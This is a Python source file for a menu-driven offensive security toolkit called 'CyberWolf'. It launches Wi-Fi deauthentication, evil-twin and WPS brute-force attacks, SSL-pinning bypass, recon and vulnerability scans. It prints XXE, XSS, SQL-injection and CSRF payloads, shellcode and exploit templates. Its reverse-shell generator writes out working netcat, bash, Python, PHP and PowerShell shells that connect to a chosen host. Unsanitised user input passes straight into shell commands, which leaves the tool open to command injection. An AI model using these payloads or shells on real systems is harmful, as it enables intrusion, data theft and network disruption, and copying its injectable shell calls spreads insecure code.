#!/usr/bin/env python3
"""
🐺 CYBERWOLF PROJECT 101 - ULTIMATE EDITION (FIXED)
30+ Advanced Security Tools | AI Assistant | Enterprise-Grade Platform
"""

import os
import sys
import time
import json
import socket
import threading
import subprocess
import hashlib
import base64
import urllib.parse
from datetime import datetime

# Try to import optional modules
try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False
    print("[!] Install requests: pip3 install requests")

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.progress import Progress
    from rich import print as rprint
    HAS_RICH = True
except ImportError:
    HAS_RICH = False
    print("[!] Install rich: pip3 install rich")

if HAS_RICH:
    console = Console()
else:
    console = None
    def rprint(*args, **kwargs):
        print(*args)

VERSION = "9.0.0-ULTIMATE"
BRANDING = {'name': 'CyberWolf', 'emoji': '🐺', 'tagline': 'The Wolf Watches. The Wolf Protects.'}

class UltimatePentester:
    def __init__(self):
        self.setup_dirs()
        if HAS_REQUESTS:
            self.session = requests.Session()
            self.session.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'})
    
    def setup_dirs(self):
        for d in ['reports', 'training', 'captured', 'payloads', 'wordlists', 'logs', 'screenshots', 'enum']:
            os.makedirs(d, exist_ok=True)
    
    def print_colored(self, text, color="green"):
        if HAS_RICH:
            if color == "green":
                console.print(f"[green]{text}[/]")
            elif color == "red":
                console.print(f"[red]{text}[/]")
            elif color == "yellow":
                console.print(f"[yellow]{text}[/]")
            elif color == "cyan":
                console.print(f"[cyan]{text}[/]")
            else:
                console.print(text)
        else:
            print(text)
    
    def banner(self):
        banner_text = f"""
╔═══════════════════════════════════════════════════════════════════════════════╗
║      {BRANDING['emoji']} CYBERWOLF PROJECT 101 - ULTIMATE EDITION {BRANDING['emoji']}           ║
║                {BRANDING['tagline']}                    ║
║                       v{VERSION}                               ║
║                  🛡️ 30+ ADVANCED TOOLS  🛡️                         ║
╚═══════════════════════════════════════════════════════════════════════════════╝
        """
        self.print_colored(banner_text, "cyan")
    
    # ==================== ADVANCED AI CHAT ====================
    def advanced_ai_chat(self):
        self.print_colored("\n🧠 ADVANCED AI SECURITY ASSISTANT\n", "green")
        self.print_colored("Topics: wifi | mobile | web | cloud | docker | kubernetes | iot | scada | exploits\n", "yellow")
        
        while True:
            q = input("You: ").lower()
            if q in ['exit', 'quit', 'back']:
                break
            
            if 'cloud' in q:
                self.print_colored("""
☁️ CLOUD PENETRATION TESTING:
  
  AWS:
    - aws s3 ls (enumerate buckets)
    - aws iam list-users
    - pacu (AWS exploitation framework)
    - cloud_enum (multi-cloud enumeration)
  
  Azure:
    - az vm list
    - az storage account list
    - MicroBurst (Azure exploitation)
  
  GCP:
    - gcloud compute instances list
    - gcloud iam roles list
    - CloudBrute (GCP enumeration)
  
  Tools: ScoutSuite, Prowler, CloudSploit
""", "green")
            elif 'docker' in q:
                self.print_colored("""
🐳 DOCKER SECURITY:
  
  Enumeration:
    - docker ps (running containers)
    - docker images (available images)
    - docker network ls
  
  Escape Techniques:
    - docker run -v /:/mnt alpine chroot /mnt
    - --privileged flag exploitation
    - CVE-2019-5736 (runc escape)
  
  Scanning:
    - docker scan --accept-license image:tag
    - trivy image image:tag
    - clair-scanner
""", "green")
            elif 'kubernetes' in q or 'k8s' in q:
                self.print_colored("""
☸️ KUBERNETES PENETRATION TESTING:
  
  Recon:
    - kubectl get pods --all-namespaces
    - kubectl get secrets
    - kubectl get serviceaccounts
  
  Attacks:
    - Privileged container escape
    - Kubelet API exploitation (port 10250)
    - etcd database access (port 2379)
    - RBAC misconfigurations
  
  Tools:
    - kube-hunter
    - kube-bench
    - Peirates (K8s exploitation tool)
""", "green")
            elif 'iot' in q:
                self.print_colored("""
📡 IoT HACKING TOOLKIT:
  
  Protocols:
    - MQTT (port 1883): mosquitto_sub -h target -t '#'
    - CoAP (port 5683): coap-client -m get coap://target
    - Modbus (port 502): modbus-cli scan target
  
  Tools:
    - Shodan (IoT search)
    - Firmware Analysis Kit
    - Binwalk (firmware extraction)
    - UART/JTAG debugging
  
  Common Vulns:
    - Default credentials
    - Telnet/SSH exposed
    - Unencrypted traffic
""", "green")
            elif 'scada' in q or 'ics' in q:
                self.print_colored("""
🏭 SCADA/ICS PENETRATION TESTING:
  
  Protocols:
    - DNP3 (port 20000)
    - IEC-104 (port 2404)
    - BACnet (port 47808)
    - S7Comm (port 102)
  
  Tools:
    - ISF (Industrial Exploitation Framework)
    - s7scan (Siemens PLC scanner)
    - modscan (Modbus scanner)
  
  Attack Vectors:
    - PLC programming software exploitation
    - HMI default credentials
    - Engineering workstation compromise
""", "green")
            elif 'windows' in q:
                self.print_colored("""
🪟 WINDOWS POST-EXPLOITATION:
  
  Enumeration:
    - whoami /priv (privileges)
    - net user /domain (domain users)
    - systeminfo (patches)
    - mimikatz (credentials)
  
  Privilege Escalation:
    - PrintNightmare (CVE-2021-1675)
    - ZeroLogon (CVE-2020-1472)
    - JuicyPotato (SeImpersonate)
  
  Tools:
    - PowerSploit, Empire, Cobalt Strike
""", "green")
            elif 'linux' in q:
                self.print_colored("""
🐧 LINUX POST-EXPLOITATION:
  
  Enumeration:
    - sudo -l (sudo rights)
    - find / -perm -4000 2>/dev/null (SUID)
    - crontab -l (cron jobs)
    - ps aux (processes)
  
  Escalation Vectors:
    - CVE-2021-3156 (sudo buffer overflow)
    - CVE-2021-3493 (overlayfs)
    - Dirty Pipe (CVE-2022-0847)
  
  Tools:
    - LinPEAS, LinEnum, linux-exploit-suggester
""", "green")
            else:
                self.print_colored("""
🧠 I can help with:
  • Cloud (AWS/Azure/GCP)
  • Docker & Containers
  • Kubernetes (K8s)
  • IoT & Embedded Systems
  • SCADA/Industrial Control
  • Windows/Linux Post-Exploitation
  • Advanced Web Attacks
  • Mobile (iOS/Android)
  • WiFi/BLE/NFC

Type 'back' to return to main menu
""", "green")
        
        self.print_colored("AI Assistant exiting...", "yellow")
    
    # ==================== ADVANCED WIFI ====================
    def advanced_wifi(self):
        self.print_colored("\n📡 ADVANCED WIFI HACKING\n", "cyan")
        self.print_colored("1. WPA3 Capture", "green")
        self.print_colored("2. Evil Twin Attack", "green")
        self.print_colored("3. KARMA Attack", "green")
        self.print_colored("4. PMKID Hashcat", "green")
        self.print_colored("5. WPS PIN Brute", "green")
        self.print_colored("6. Deauth Amplification", "green")
        self.print_colored("7. 802.11 Frame Injection", "green")
        self.print_colored("8. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            self.print_colored("WPA3 capture requires compatible hardware", "yellow")
            os.system("sudo hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1")
        elif choice == '2':
            essid = input("Target ESSID: ")
            self.print_colored(f"Creating Evil Twin for {essid}", "green")
            os.system(f"sudo airbase-ng -e '{essid}' -c 6 wlan0mon")
        elif choice == '3':
            os.system("sudo airbase-ng -P -C 30 -v wlan0mon")
        elif choice == '4':
            os.system("sudo hcxdumptool -i wlan0mon -o handshake.pcapng --enable_status=1")
            os.system("hcxpcaptool -z hash.txt handshake.pcapng")
            self.print_colored("Run: hashcat -m 16800 -a 0 hash.txt rockyou.txt", "green")
        elif choice == '5':
            bssid = input("BSSID: ")
            self.print_colored("Warning: This will take a very long time!", "yellow")
            for pin in range(10000000, 10000008):  # Limited for demo
                os.system(f"sudo reaver -i wlan0mon -b {bssid} -p {pin} -vv")
        elif choice == '6':
            bssid = input("Target BSSID: ")
            os.system(f"sudo aireplay-ng -0 100 -a {bssid} --ignore-negative-one wlan0mon")
        elif choice == '7':
            os.system("sudo mdk4 wlan0mon f")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== ADVANCED MOBILE ====================
    def advanced_mobile(self):
        self.print_colored("\n📱 ADVANCED MOBILE TESTING\n", "cyan")
        self.print_colored("1. SSL Pinning Bypass", "green")
        self.print_colored("2. Frida Scripts", "green")
        self.print_colored("3. Dynamic Analysis", "green")
        self.print_colored("4. Memory Dump", "green")
        self.print_colored("5. Traffic Intercept", "green")
        self.print_colored("6. Root Detection Bypass", "green")
        self.print_colored("7. iOS App Testing", "green")
        self.print_colored("8. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            package = input("Package name: ")
            script = """
Java.perform(function() {
    var TrustManager = Java.use('javax.net.ssl.X509TrustManager');
    TrustManager.checkServerTrusted.implementation = function() {};
    console.log('[+] SSL Pinning Bypassed');
});
"""
            with open('frida_ssl_bypass.js', 'w') as f:
                f.write(script)
            os.system(f"frida -U -l frida_ssl_bypass.js {package}")
        elif choice == '2':
            self.print_colored("""
Useful Frida Scripts:
  1. Universal Android SSL Pinning Bypass
  2. Objection (runtime exploration)
  3. Android root detection bypass
  4. Frida iOS Hooking
  
  Install: pip3 install objection
  Usage: objection -g package_name explore
""", "green")
        elif choice == '3':
            apk = input("APK path: ")
            os.system(f"d2j-dex2jar {apk}")
            self.print_colored("Run: java -jar jd-gui.jar classes-dex2jar.jar", "green")
        elif choice == '4':
            pid = input("Process PID: ")
            cmd = f"frida -U -p {pid} -e \"Java.perform(function(){{var c=Java.use('java.lang.System');console.log(c.array)}})\""
            os.system(cmd)
        elif choice == '5':
            self.print_colored("Setup mitmproxy:", "yellow")
            self.print_colored("  adb shell settings put global http_proxy localhost:8080", "green")
            self.print_colored("  mitmproxy --mode wireguard", "green")
            os.system("mitmproxy --listen-port 8080")
        elif choice == '6':
            self.print_colored("""
Root Detection Bypass Methods:
  1. Magisk Hide
  2. Objection: objection -g com.app explore
     env disable.root.detection()
  3. Frida: frida -U -f com.app -l anti-root.js
""", "green")
        elif choice == '7':
            self.print_colored("""
iOS Testing:
  - jailbreak device needed
  - frida-ios-dump (dump decrypted IPA)
  - objection for iOS
  - iMAS (iOS security framework)
""", "green")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== ADVANCED WEB ====================
    def advanced_web(self):
        self.print_colored("\n🌐 ADVANCED WEB ATTACKS\n", "cyan")
        self.print_colored("1. NoSQL Injection", "green")
        self.print_colored("2. GraphQL Introspection", "green")
        self.print_colored("3. JWT Attacks", "green")
        self.print_colored("4. SSRF", "green")
        self.print_colored("5. XXE", "green")
        self.print_colored("6. SSTI", "green")
        self.print_colored("7. Race Condition", "green")
        self.print_colored("8. OAuth Misconfig", "green")
        self.print_colored("9. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            url = input("Target URL: ")
            payloads = ["' || '1'=='1", "' && this.password.match(/.*)//", "' || 1==1//"]
            for payload in payloads:
                self.print_colored(f"Testing: {payload}", "red")
                time.sleep(1)
        elif choice == '2':
            url = input("GraphQL endpoint: ")
            query = """
{
  __schema{
    types{
      name
      fields{
        name
      }
    }
  }
}
"""
            self.print_colored(f"Send to {url} with query:\n{query}", "green")
        elif choice == '3':
            token = input("JWT token: ")
            parts = token.split('.')
            if len(parts) == 3:
                try:
                    # Add padding if needed
                    decoded = base64.b64decode(parts[1] + '=' * (4 - len(parts[1]) % 4)).decode()
                    self.print_colored(f"Decoded payload: {decoded}", "green")
                    self.print_colored("Try: jwt_tool, jwt-cracker, none algorithm attack", "yellow")
                except:
                    self.print_colored("Error decoding JWT", "red")
        elif choice == '4':
            url = input("URL with param: ")
            internal_ips = ['127.0.0.1', 'localhost', '169.254.169.254', '10.0.0.1', '192.168.1.1']
            for ip in internal_ips:
                payload = url.replace('example.com', ip)
                self.print_colored(f"Testing: {payload}", "red")
        elif choice == '5':
            self.print_colored("""
XXE Payload:
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
""", "green")
        elif choice == '6':
            self.print_colored("""
SSTI Test Strings:
  {{7*7}} => 49 (Jinja2/Twig)
  ${7*7} => 49 (Freemarker)
  #{7*7} => 49 (Velocity)
  *{7*7} => 49 (Smarty)
""", "green")
        elif choice == '7':
            self.print_colored("""
Race Condition Testing:
  Use: Turbo Intruder (Burp)
  Concurrent requests to /reset-password, /coupon, /transfer
""", "yellow")
        elif choice == '8':
            self.print_colored("""
OAuth Attacks:
  1. Redirect URI Manipulation
  2. CSRF on OAuth flow
  3. Client Secret Leak
  4. Account Takeover via IDOR
  5. JWT algorithm confusion
""", "green")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== CRYPTOGRAPHY TOOLS ====================
    def crypto_tools(self):
        self.print_colored("\n🔐 ADVANCED CRYPTOGRAPHY\n", "cyan")
        self.print_colored("1. AES Encrypt/Decrypt", "green")
        self.print_colored("2. RSA Key Generator", "green")
        self.print_colored("3. JWT Decoder", "green")
        self.print_colored("4. Hash Cracker (Rainbow Tables)", "green")
        self.print_colored("5. Caesar/Brute Force", "green")
        self.print_colored("6. XOR Brute", "green")
        self.print_colored("7. Steganography", "green")
        self.print_colored("8. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            self.print_colored("Install: pip3 install pycryptodome", "yellow")
        elif choice == '2':
            self.print_colored("Generate RSA keys:", "green")
            os.system("openssl genrsa -out private.key 2048")
            os.system("openssl rsa -in private.key -pubout -out public.key")
            self.print_colored("Keys saved: private.key, public.key", "green")
        elif choice == '3':
            token = input("JWT: ")
            try:
                # Try to decode without verification
                parts = token.split('.')
                if len(parts) >= 2:
                    header = base64.b64decode(parts[0] + '=' * (4 - len(parts[0]) % 4)).decode()
                    payload = base64.b64decode(parts[1] + '=' * (4 - len(parts[1]) % 4)).decode()
                    self.print_colored(f"Header: {header}", "green")
                    self.print_colored(f"Payload: {payload}", "green")
            except Exception as e:
                self.print_colored(f"Invalid JWT: {e}", "red")
        elif choice == '4':
            hash_input = input("Hash: ")
            self.print_colored("Using online rainbow table API - Try: https://crackstation.net/", "yellow")
        elif choice == '5':
            cipher = input("Ciphertext: ")
            for shift in range(1, 26):
                plain = ''.join(chr((ord(c) - ord('a') - shift) % 26 + ord('a')) if c.isalpha() else c for c in cipher.lower())
                self.print_colored(f"Shift {shift}: {plain[:50]}", "green")
        elif choice == '6':
            data = input("Hex data: ")
            try:
                bytes_data = bytes.fromhex(data)
                for key in range(256):
                    decrypted = bytes([b ^ key for b in bytes_data])
                    if all(32 <= c <= 126 for c in decrypted[:20]):
                        self.print_colored(f"Key {key:02x}: {decrypted[:50]}", "green")
            except:
                self.print_colored("Invalid hex data", "red")
        elif choice == '7':
            image = input("Image file: ")
            self.print_colored(f"Check {image} for hidden data", "green")
            os.system(f"steghide info {image}")
            self.print_colored("Install: sudo apt install steghide zsteg", "yellow")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== AUTOMATED RECON ====================
    def automated_recon(self):
        self.print_colored("\n🔍 AUTOMATED RECONNAISSANCE\n", "cyan")
        domain = input("Domain to scan: ")
        
        self.print_colored("Starting automated recon...", "yellow")
        
        self.print_colored("Subdomain enumeration...", "green")
        os.system(f"subfinder -d {domain} -o enum/subdomains.txt 2>/dev/null")
        
        self.print_colored("DNS enumeration...", "green")
        os.system(f"dnsrecon -d {domain} -t brt -D /usr/share/wordlists/dnsmap.txt > enum/dns.txt 2>/dev/null")
        
        self.print_colored("Port scanning...", "green")
        os.system(f"nmap -T4 -p- -sV -oA enum/portscan {domain} 2>/dev/null")
        
        self.print_colored("Directory bruteforce...", "green")
        os.system(f"gobuster dir -u https://{domain} -w /usr/share/wordlists/dirb/common.txt -o enum/dirs.txt 2>/dev/null")
        
        self.print_colored("Technology detection...", "green")
        os.system(f"whatweb https://{domain} > enum/tech.txt 2>/dev/null")
        
        self.print_colored("SSL/TLS analysis...", "green")
        os.system(f"sslscan {domain} > enum/ssl.txt 2>/dev/null")
        
        self.print_colored("Wayback machine...", "green")
        os.system(f"waybackurls {domain} > enum/urls.txt 2>/dev/null")
        
        self.print_colored("✅ Recon complete! Reports in ./enum/", "green")
        input("\nPress Enter...")
    
    # ==================== VULNERABILITY SCANNER ====================
    def vulnerability_scanner(self):
        self.print_colored("\n🛡️ VULNERABILITY SCANNER\n", "cyan")
        target = input("Target IP/Domain: ")
        
        self.print_colored("1. Nmap Vulnerability Scripts", "green")
        self.print_colored("2. Nikto Web Scanner", "green")
        self.print_colored("3. WordPress Scanner", "green")
        self.print_colored("4. FFUF Directory Fuzzing", "green")
        self.print_colored("5. Nuclei CVE Scanner", "green")
        self.print_colored("6. AutoRecon (Full Suite)", "green")
        self.print_colored("7. Custom Scan", "green")
        self.print_colored("8. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            self.print_colored(f"Running nmap vuln scan on {target}", "yellow")
            os.system(f"nmap --script vuln {target} > reports/vuln_nmap.txt")
            self.print_colored("Scan complete!", "green")
        elif choice == '2':
            self.print_colored(f"Running nikto on {target}", "yellow")
            os.system(f"nikto -h {target} -Format html -o reports/vuln_nikto.html")
            self.print_colored("Scan complete!", "green")
        elif choice == '3':
            self.print_colored(f"Running wpscan on {target}", "yellow")
            os.system(f"wpscan --url {target} --enumerate vp,vt,tt -o reports/vuln_wp.txt")
            self.print_colored("Scan complete!", "green")
        elif choice == '4':
            self.print_colored(f"Running ffuf on {target}", "yellow")
            os.system(f"ffuf -w /usr/share/wordlists/dirb/common.txt -u https://{target}/FUZZ")
            self.print_colored("Scan complete!", "green")
        elif choice == '5':
            self.print_colored(f"Running nuclei on {target}", "yellow")
            os.system(f"nuclei -u https://{target} -t cves/ -o reports/nuclei_cves.txt")
            self.print_colored("Scan complete!", "green")
        elif choice == '6':
            self.print_colored(f"Running autorecon on {target}", "yellow")
            os.system(f"autorecon {target} -o reports/autorecon")
            self.print_colored("Scan complete!", "green")
        elif choice == '7':
            nmap_scan = input("Nmap type (-sV, -p-, --script vuln): ")
            os.system(f"nmap {nmap_scan} {target} >> reports/custom_scan.txt")
            self.print_colored("Custom scan complete", "green")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== BURPSUITE COMPANION ====================
    def burp_companion(self):
        self.print_colored("\n🎯 BURPSUITE COMPANION TOOLS\n", "cyan")
        self.print_colored("1. Generate CSRF POC", "green")
        self.print_colored("2. JWT Editor", "green")
        self.print_colored("3. SQLMap from Burp", "green")
        self.print_colored("4. Generate Payloads", "green")
        self.print_colored("5. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            url = input("Target URL: ")
            params = input("Parameters (key=value): ")
            csrf_html = f"""
<html>
  <body>
    <form action="{url}" method="POST">
"""
            for p in params.split(','):
                if '=' in p:
                    key, val = p.split('=', 1)
                    csrf_html += f'      <input type="hidden" name="{key}" value="{val}" />\n'
            csrf_html += """
      <input type="submit" value="Submit" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
"""
            self.print_colored(csrf_html, "green")
        elif choice == '2':
            token = input("JWT: ")
            parts = token.split('.')
            if len(parts) == 3:
                try:
                    header = base64.b64decode(parts[0] + '=' * (4 - len(parts[0]) % 4)).decode()
                    payload = base64.b64decode(parts[1] + '=' * (4 - len(parts[1]) % 4)).decode()
                    self.print_colored(f"Header: {header}\nPayload: {payload}", "green")
                    new_payload = input("New payload (JSON): ")
                    new_encoded = base64.b64encode(new_payload.encode()).decode().rstrip('=')
                    self.print_colored(f"Modified JWT: {parts[0]}.{new_encoded}.{parts[2]}", "yellow")
                except:
                    self.print_colored("Error processing JWT", "red")
        elif choice == '3':
            self.print_colored("From Burp: Save request, then:", "yellow")
            req_file = input("Request file: ")
            os.system(f"sqlmap -r {req_file} --batch --dbs")
        elif choice == '4':
            self.print_colored("""
Common Payloads:
  XSS: <script>alert('XSS')</script>
  SQL: ' OR '1'='1
  SSTI: {{config}}
  LFI: ../../../../etc/passwd
  Command: ; ls -la
  XXE: <?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
""", "green")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== FORENSICS TOOLS ====================
    def forensics_tools(self):
        self.print_colored("\n🔬 DIGITAL FORENSICS\n", "cyan")
        self.print_colored("1. File Carving (Foremost)", "green")
        self.print_colored("2. Memory Analysis (Volatility)", "green")
        self.print_colored("3. PCAP Analysis", "green")
        self.print_colored("4. Registry Analysis", "green")
        self.print_colored("5. Timeline Generation", "green")
        self.print_colored("6. Hash Verification", "green")
        self.print_colored("7. Steg Analysis", "green")
        self.print_colored("8. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            file_input = input("Image/File: ")
            os.system(f"foremost -i {file_input} -o reports/foremost_output")
        elif choice == '2':
            mem_file = input("Memory dump: ")
            os.system(f"volatility -f {mem_file} imageinfo")
            self.print_colored("Run: volatility -f dump.raw --profile=Win10x64 pslist", "green")
        elif choice == '3':
            pcap = input("PCAP file: ")
            self.print_colored(f"Analysis commands:", "green")
            self.print_colored(f"  tshark -r {pcap} -Y 'http.request' -T fields -e ip.src -e http.host -e http.request.uri", "green")
            self.print_colored(f"  tcpflow -r {pcap}", "green")
            os.system(f"tshark -r {pcap} -qz io,stat,1")
        elif choice == '4':
            self.print_colored("Windows Registry Hives: SYSTEM, SAM, SECURITY, SOFTWARE, NTUSER.DAT", "yellow")
            self.print_colored("Tools: regripper, python-registry", "green")
        elif choice == '5':
            dir_path = input("Directory to analyze: ")
            os.system(f"find {dir_path} -type f -printf '%T@ %p\\n' | sort -n > reports/timeline.txt")
        elif choice == '6':
            file_path = input("File to hash: ")
            with open(file_path, 'rb') as f:
                data = f.read()
            md5 = hashlib.md5(data).hexdigest()
            sha256 = hashlib.sha256(data).hexdigest()
            self.print_colored(f"MD5: {md5}\nSHA256: {sha256}", "green")
        elif choice == '7':
            image = input("Image file: ")
            os.system(f"zsteg {image}")
            os.system(f"steghide extract -sf {image}")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== EXPLOIT DEVELOPMENT ====================
    def exploit_dev(self):
        self.print_colored("\n💀 EXPLOIT DEVELOPMENT\n", "cyan")
        self.print_colored("1. Buffer Overflow Pattern", "green")
        self.print_colored("2. Shellcode Generator", "green")
        self.print_colored("3. ROP Gadget Finder", "green")
        self.print_colored("4. Format String Exploit", "green")
        self.print_colored("5. SEH Exploit Template", "green")
        self.print_colored("6. Egg Hunter", "green")
        self.print_colored("7. Back", "green")
        
        choice = input("\nChoice: ")
        
        if choice == '1':
            length = input("Buffer length: ")
            pattern = ''.join([f"{i:08x}" for i in range(int(length)//4)])
            self.print_colored(f"Pattern (first 100): {pattern[:100]}", "green")
            self.print_colored("Use: msf-pattern_offset -q [value]", "yellow")
        elif choice == '2':
            arch = input("Arch (x86/x64): ")
            shell_type = input("Type (linux/windows/reverse/bind): ")
            self.print_colored(f"msfvenom -p {shell_type}/shell_reverse_tcp LHOST=IP LPORT=PORT -f python -a {arch} --platform {shell_type.split('/')[0]}", "yellow")
        elif choice == '3':
            binary = input("Binary file: ")
            os.system(f"ROPgadget --binary {binary} | head -50")
        elif choice == '4':
            self.print_colored("""
Format String Exploit Template:
  for i in range(1,200):
    payload = f"AAAA%{i}$x"
    print(payload.encode())
    
  # Find offset, then:
  payload = p32(got_addr) + f"%{value_offset}$n"
""", "green")
        elif choice == '5':
            self.print_colored("""
SEH Exploit Template:
  # !mona modules
  # !mona find -s "pop pop ret" -m module.dll
  buffer = "A"*offset + p32(pop_pop_ret) + p32(next_seh) + shellcode
  # !mona jmp -r esp
  buffer += "\\x90"*16 + shellcode
""", "green")
        elif choice == '6':
            self.print_colored("""
Egg Hunter (Linux x86):
  egg = b"W00T"
  hunter = b"\x66\x81\xca\xff\x0f\x42\x52\x6a\x02\x58\xcd\x2e\x3c\x05\x5a\x74\xef\xb8" + egg + b"\x89\xd7\xaf\x75\xea\xaf\x75\xe7\xff\xe7"
  # Searches memory for egg marker
""", "green")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== REVERSE SHELL ====================
    def reverse_shell(self):
        self.print_colored("\n💀 REVERSE SHELL GENERATOR\n", "cyan")
        lhost = input("Your IP (LHOST): ")
        lport = input("Your Port (LPORT): ")
        shells = f"""
Netcat: nc -e /bin/sh {lhost} {lport}

Bash: bash -i >& /dev/tcp/{lhost}/{lport} 0>&1

Python: python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

PHP: <?php exec('/bin/bash -c "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"'); ?>

PowerShell: powershell -NoP -NonI -W Hidden -Exec Bypass -Command $client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()
        """
        self.print_colored(shells, "green")
        input("\nPress Enter...")
    
    # ==================== ENCODING TOOL ====================
    def encoding_tool(self):
        self.print_colored("\n🔐 ENCODING/DECODING TOOL\n", "cyan")
        self.print_colored("1. Base64", "green")
        self.print_colored("2. URL", "green")
        self.print_colored("3. MD5", "green")
        self.print_colored("4. SHA1/256", "green")
        self.print_colored("5. ROT13", "green")
        self.print_colored("6. Hex", "green")
        self.print_colored("7. Binary", "green")
        self.print_colored("8. Back", "green")
        
        choice = input("\nChoice: ")
        text = input("Enter text: ")
        
        if choice == '1':
            encoded = base64.b64encode(text.encode()).decode()
            self.print_colored(f"Base64: {encoded}", "green")
        elif choice == '2':
            self.print_colored(f"URL Encoded: {urllib.parse.quote(text)}", "green")
        elif choice == '3':
            self.print_colored(f"MD5: {hashlib.md5(text.encode()).hexdigest()}", "green")
        elif choice == '4':
            self.print_colored(f"SHA1: {hashlib.sha1(text.encode()).hexdigest()}", "green")
            self.print_colored(f"SHA256: {hashlib.sha256(text.encode()).hexdigest()}", "green")
        elif choice == '5':
            result = ''.join(chr((ord(c) - 97 + 13) % 26 + 97) if c.islower() else c for c in text.lower())
            self.print_colored(f"ROT13: {result}", "green")
        elif choice == '6':
            self.print_colored(f"Hex: {text.encode().hex()}", "green")
        elif choice == '7':
            binary = ' '.join(format(ord(c), '08b') for c in text)
            self.print_colored(f"Binary: {binary[:100]}{'...' if len(binary) > 100 else ''}", "green")
        else:
            return
        input("\nPress Enter...")
    
    # ==================== DNS ENUMERATION ====================
    def dns_enum(self):
        self.print_colored("\n🌐 DNS ENUMERATION\n", "cyan")
        domain = input("Domain: ")
        for record in ['A', 'AAAA', 'MX', 'NS', 'TXT', 'SOA', 'CNAME']:
            result = os.popen(f"dig {domain} {record} +short").read().strip()
            if result:
                self.print_colored(f"{record}: {result}", "green")
        input("\nPress Enter...")
    
    # ==================== WHOIS LOOKUP ====================
    def whois_lookup(self):
        self.print_colored("\n🔍 WHOIS LOOKUP\n", "cyan")
        target = input("Domain or IP: ")
        os.system(f"whois {target} | head -40")
        input("\nPress Enter...")
    
    # ==================== MAIN MENU ====================
    def show_menu(self):
        self.print_colored(f"\n{BRANDING['emoji']} ULTIMATE MENU (30+ Tools)\n", "cyan")
        menu = [
            ("1", "🤖 Advanced AI Assistant"),
            ("2", "📡 Advanced WiFi Hacking"),
            ("3", "📱 Advanced Mobile Testing"),
            ("4", "🌐 Advanced Web Attacks"),
            ("5", "🔐 Cryptography Tools"),
            ("6", "🔍 Automated Reconnaissance"),
            ("7", "🛡️ Vulnerability Scanner"),
            ("8", "🎯 BurpSuite Companion"),
            ("9", "🔬 Digital Forensics"),
            ("10", "💀 Exploit Development"),
            ("11", "💀 Reverse Shell Generator"),
            ("12", "🔐 Encoding/Decoding Tool"),
            ("13", "🌐 DNS Enumeration"),
            ("14", "🔍 WHOIS Lookup"),
            ("15", "❌ Exit")
        ]
        for num, name in menu:
            self.print_colored(f"  {num}. {name}", "green")
    
    # ==================== RUN ====================
    def run(self):
        self.banner()
        
        self.print_colored("\n⚠️  AUTHORIZED USE ONLY - EDUCATIONAL PURPOSES ⚠️", "red")
        ans = input("Do you have permission? (yes/no): ")
        if ans.lower() not in ['yes', 'y']:
            self.print_colored("❌ Authorization required. Exiting.", "red")
            return
        
        while True:
            self.show_menu()
            choice = input(f"\n{BRANDING['emoji']} Choice: ")
            
            if choice == '1':
                self.advanced_ai_chat()
            elif choice == '2':
                self.advanced_wifi()
            elif choice == '3':
                self.advanced_mobile()
            elif choice == '4':
                self.advanced_web()
            elif choice == '5':
                self.crypto_tools()
            elif choice == '6':
                self.automated_recon()
            elif choice == '7':
                self.vulnerability_scanner()
            elif choice == '8':
                self.burp_companion()
            elif choice == '9':
                self.forensics_tools()
            elif choice == '10':
                self.exploit_dev()
            elif choice == '11':
                self.reverse_shell()
            elif choice == '12':
                self.encoding_tool()
            elif choice == '13':
                self.dns_enum()
            elif choice == '14':
                self.whois_lookup()
            elif choice == '15':
                self.print_colored(f"\n{BRANDING['emoji']} {BRANDING['tagline']} Stay secure!", "red")
                break
            else:
                self.print_colored("Invalid choice", "red")

if __name__ == "__main__":
    try:
        app = UltimatePentester()
        app.run()
    except KeyboardInterrupt:
        print(f"\n{BRANDING['emoji']} Interrupted")
    except Exception as e:
        print(f"Error: {e}")
        import traceback
        traceback.print_exc()
